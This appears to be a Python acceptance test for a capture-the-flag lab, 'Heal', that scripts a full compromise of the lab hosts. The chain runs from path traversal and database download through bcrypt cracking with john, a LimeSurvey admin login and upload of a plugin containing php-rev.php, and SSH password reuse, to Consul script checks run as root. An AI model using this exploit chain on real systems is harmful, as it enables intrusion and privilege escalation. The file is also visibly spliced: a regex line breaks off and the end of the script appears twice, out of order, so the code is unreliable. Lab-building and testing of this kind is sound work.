#!/usr/bin/env python3
"""Full fresh-target player-path acceptance for Heal: Web -> User -> Root."""

from __future__ import annotations

import base64
import json
import os
import re
import sqlite3
import subprocess
import tempfile
import time
import zipfile
from pathlib import Path

import requests

ROOT = Path(__file__).resolve().parents[3]
FLAGS = json.loads((ROOT / "labs/heal/flags/releases/0.1.0.json").read_text(encoding="utf-8"))["flags"]
WORDLIST = Path(__file__).with_name("wordlist.txt")
FIXTURE = Path(__file__).with_name("fixtures") / "HealProof"

WEB = "http://heal.ttp"
API = "http://api.heal.ttp"
SURVEY = "http://take-survey.heal.ttp"
SSH_PORT = int(os.environ.get("HEAL_SSH_PORT", "12222"))


def require(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)


def csrf_token(html: str) -> str:
    for tag in re.findall(r"<input\b[^>]*>", html, re.I):
        if not re.search(r'name=["\']YII_CSRF_TOKEN["\']', tag, re.I):
            continue
        match = re.search(r'value=["\']([^"\']+)["\']', tag, re.I)
        if match:
            return match.group(1)
    raise AssertionError("LimeSurvey CSRF token was not found")


def ssh(command: str, password: str) -> str:
    env = os.environ.copy()
    env["SSHPASS"] = password
    result = subprocess.run(
        [
            "sshpass", "-e", "ssh", "-T", "-p", str(SSH_PORT),
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "PreferredAuthentications=password",
            "-o", "PubkeyAuthentication=no",
            "-o", "ConnectTimeout=8",
            "ron@127.0.0.1", command,
        ],
        env=env,
        text=True,
        capture_output=True,
        timeout=35,
    )
    if result.returncode != 0:
        raise AssertionError("SSH command failed: " + result.stderr[-1200:])
    return result.stdout.strip()


def register_service_check(service_id: str, args: list[str], password: str, consul_key: str) -> str:
    service = {
        "Name": service_id,
        "Address": "127.0.0.1",
        "Port": 4444,
        "Check": {
            "Args": args,
            "Interval": "2s",
        },
    }
    payload = base64.b64encode(json.dumps(service).encode("utf-8")).decode("ascii")
    remote = (
        "printf %s " + payload
        + " | base64 -d | curl -fsS -X PUT "
        + "-H 'X-Consul-Token: " + consul_key + "' "
        + "-H 'Content-Type: application/json' --data-binary @- "
        + "http://127.0.0.1:8500/v1/agent/service/register >/dev/null; "
        + "sleep 3; curl -fsS http://127.0.0.1:8500/v1/agent/checks"
    )
    checks = json.loads(ssh(remote, password))
    matching = [
        item for item in checks.values()
        if item.get("ServiceName") == service_id
    ]
    require(bool(matching), "Consul did not register the service check")
    return str(matching[0].get("Output", "")).strip()


def main() -> None:
    # Recon starts with the default HTTP host, then follows the business site.
    redirect = requests.get("http://127.0.0.1/", allow_redirects=False, timeout=15)
    require(redirect.status_code in (301, 302), "Default HTTP host did not redirect")
    require("heal.ttp" in redirect.headers.get("Location", ""), "Initial redirect did not reveal heal.ttp")

    home = requests.get(WEB, timeout=30)
    require(home.status_code == 200 and "Fast Resume Builder" in home.text, "Resume Builder frontend is unavailable")

    # Inspect the real CRA development assets to discover the API and survey hosts.
    source_map = None
    for path in ("/static/js/bundle.js.map", "/static/js/main.chunk.js.map", "/static/js/main.js.map"):
        response = requests.get(WEB + path, timeout=30)
        if response.status_code == 200 and "sourcesContent" in response.text:
            source_map = response.text
            break
    require(source_map is not None, "Create React App source map was not exposed")
    require("api.heal.ttp" in source_map, "Frontend assets did not reveal the Rails API hostname")
    require("take-survey.heal.ttp" in source_map, "Frontend assets did not reveal the survey hostname")

    survey_id = int(requests.get(WEB + "/survey.json", timeout=15).json()["surveyId"])
    survey_page = requests.get(
        SURVEY + "/index.php/" + str(survey_id) + "?lang=en",
        timeout=30,
    )
    require(survey_page.status_code == 200 and "Heal Feedback Survey" in survey_page.text,
            "Imported LimeSurvey feedback survey is unavailable")

    # Register normally and use the same resume export/download workflow as the UI.
    app = requests.Session()
    signup = app.post(
        API + "/signup",
        json={
            "username": "heal-e2e",
            "email": "heal-e2e@example.test",
            "password": "Heal-E2E-2026!",
        },
        timeout=20,
    )
    require(signup.status_code == 201, "Normal account registration failed")
    auth = {"Authorization": "Bearer " + signup.json()["token"]}

    export = app.post(
        API + "/exports",
        headers=auth,
        json={
            "format": "pdf",
            "content": "<html><body><h1>Heal E2E Resume</h1><p>Normal export workflow</p></body></html>",
        },
        timeout=60,
    )
    require(export.status_code == 201, "Normal resume PDF export failed")
    filename = export.json()["filename"]
    pdf = app.get(API + "/download", params={"filename": filename}, headers=auth, timeout=30)
    require(pdf.status_code == 200 and pdf.content.startswith(b"%PDF"), "Normal PDF download failed")

    # The authenticated download route joins the supplied filename without a
    # containment check. Verify that it discloses the actual SQLite database.
    database = app.get(
        API + "/download",
        params={"filename": "../../storage/development.sqlite3"},
        headers=auth,
        timeout=30,
    )
    require(database.status_code == 200 and database.content.startswith(b"SQLite format 3"),
            "Authenticated path traversal did not disclose the SQLite database")

    with tempfile.TemporaryDirectory(prefix="heal-e2e-") as temp_dir:
        database_path = Path(temp_dir) / "development.sqlite3"
        database_path.write_bytes(database.content)
        connection = sqlite3.connect(str(database_path))
        row = connection.execute(
            "SELECT password_digest FROM users WHERE username = ?",
            ("ralph",),
        ).fetchone()
        connection.close()
        require(row is not None, "The disclosed database did not contain the Ralph account")

        hash_path = Path(temp_dir) / "ralph.hash"
        hash_path.write_text("ralph:" + row[0] + "\n", encoding="utf-8")
        pot_path = Path(temp_dir) / "john.pot"
        subprocess.run(
            [
                "john", "--format=bcrypt", "--wordlist=" + str(WORDLIST),
                "--pot=" + str(pot_path), str(hash_path),
            ],
            text=True,
            capture_output=True,
            timeout=90,
        )
        shown = subprocess.run(
            [
                "john", "--show", "--format=bcrypt",
                "--pot=" + str(pot_path), str(hash_path),
            ],
            text=True,
            capture_output=True,
            timeout=20,
        )
        require("147258369" in shown.stdout, "The Rails bcrypt hash was not recovered with the audit wordlist")

    # Authenticate to the real LimeSurvey administrator interface.
    survey_session = requests.Session()
    login_url = SURVEY + "/index.php/admin/authentication/sa/login"
    login_page = survey_session.get(login_url, timeout=30)
    login = survey_session.post(
        login_url,
        data={
            "user": "ralph",
            "password": "147258369",
            "authMethod": "Authdb",
            "loginlang": "en",
            "action": "login",
            "login_submit": "login",
            "YII_CSRF_TOKEN": csrf_token(login_page.text),
        },
        allow_redirects=True,
        timeout=30,
    )
    require(login.status_code == 200, "LimeSurvey administrator authentication failed")

    # Upload and install a benign ZIP extension through LimeSurvey's own
    # PluginManager. The included php-rev.php is then requested directly,
    # matching the original machine's PHP file execution behavior.
    plugin_zip = Path(tempfile.gettempdir()) / "HealProof.zip"
    with zipfile.ZipFile(plugin_zip, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.write(FIXTURE / "config.xml", "HealProof/config.xml")
        archive.write(FIXTURE / "HealProof.php", "HealProof/HealProof.php")
        archive.write(FIXTURE / "php-rev.php", "HealProof/php-rev.php")

    manager_url = SURVEY + "/index.php/admin/pluginmanager?sa=index"
    manager = survey_session.get(manager_url, timeout=30)
    with plugin_zip.open("rb") as plugin_file:
        upload = survey_session.post(
            SURVEY + "/index.php/admin/pluginmanager?sa=upload",
            data={
                "YII_CSRF_TOKEN": csrf_token(manager.text),
                "lid": "$lid",
                "action": "templateupload",
            },
            files={"the_file": ("HealProof.zip", plugin_file, "application/zip")},
            allow_redirects=True,
            timeout=60,
        )
    require(upload.status_code == 200, "LimeSurvey rejected the plugin ZIP upload")

    confirm = survey_session.get(
        SURVEY + "/index.php/admin/pluginmanager?sa=uploadConfirm",
        timeout=30,
    )
    require("HealProof" in confirm.text, "LimeSurvey did not parse the uploaded plugin metadata")

    install = survey_session.post(
        SURVEY + "/index.php/admin/pluginmanager?sa=installUploadedPlugin",
        data={
            "YII_CSRF_TOKEN": csrf_token(confirm.text),
            "isUpdate": "false",
        },
        allow_redirects=True,
        timeout=60,
    )
    require(install.status_code == 200, "LimeSurvey plugin installation failed")

    php_endpoint = SURVEY + "/upload/plugins/HealProof/php-rev.php"
    proof_response = requests.get(php_endpoint, timeout=20)
    require(proof_response.status_code == 200, "Installed php-rev.php was not directly reachable")
    proof = proof_response.json()
    require(int(proof.get("effective_uid", -1)) == 33, "Uploaded PHP file did not execute as www-data")
    require(proof.get("web_flag") == FLAGS["web"], "Web flag did not match the release manifest")

    config = proof.get("config", "")
    password_match = re.search(r"'password'\s*=>\s*'([^']+)'", config)
    require(password_match is not None, "LimeSurvey configuration did not disclose its database credential")
    db_password = password_match.group(1)

    # The survey database credential is reused by the normal Linux SSH account.
    user_flag = ssh("cat /home/ron/user.txt", db_password)
    require(user_flag == FLAGS["user"], "SSH User flag did not match the release manifest")

    consul_config = ssh("cat /etc/consul.d/heal.hcl", db_password)
    require("enable_script_checks = true" in consul_config, "Consul script checks were not enabled")
    require('acl_datacenter = "heal-server"' in consul_config, "Consul ACL datacenter setting was not present")
    require('acl_default_policy = "allow"' in consul_config, "Consul anonymous ACL policy was not permissive")
    key_match = re.search(r'(?m)^encrypt\\s*=\\s*"([^"]+)"\\s*
    require(root_output == FLAGS["root"], "Consul service check did not return the Root flag")

    print("PASS: fresh-target Heal path from business reconnaissance through Web, SSH User, and Consul Root.")
    print("PASS: Web/User/Root Flags exactly match the immutable release manifest.")


if __name__ == "__main__":
    main()
, consul_config)
    require(key_match is not None, "Consul gossip encryption key was not found in its configuration")
    consul_key = key_match.group(1)
    require(len(base64.b64decode(consul_key, validate=True)) == 32,
            "Consul gossip encryption key was not a valid 32-byte base64 key")

    # Register real services with embedded script checks through the same
    # Consul Agent endpoint used by the original machine. The original PoC
    # passes the discovered gossip key in X-Consul-Token; default-allow ACL
    # behavior permits the request and the root-owned agent runs the check.
    uid_output = register_service_check(
        "heal-e2e-uid-service", ["/usr/bin/id", "-u"], db_password, consul_key
    )
    require(uid_output == "0", "Consul service check did not execute with root privileges")

    root_output = register_service_check(
        "heal-e2e-root-service", ["/bin/cat", "/root/root.txt"], db_password, consul_key
    )
    require(root_output == FLAGS["root"], "Consul service check did not return the Root flag")

    print("PASS: fresh-target Heal path from business reconnaissance through Web, SSH User, and Consul Root.")
    print("PASS: Web/User/Root Flags exactly match the immutable release manifest.")


if __name__ == "__main__":
    main()
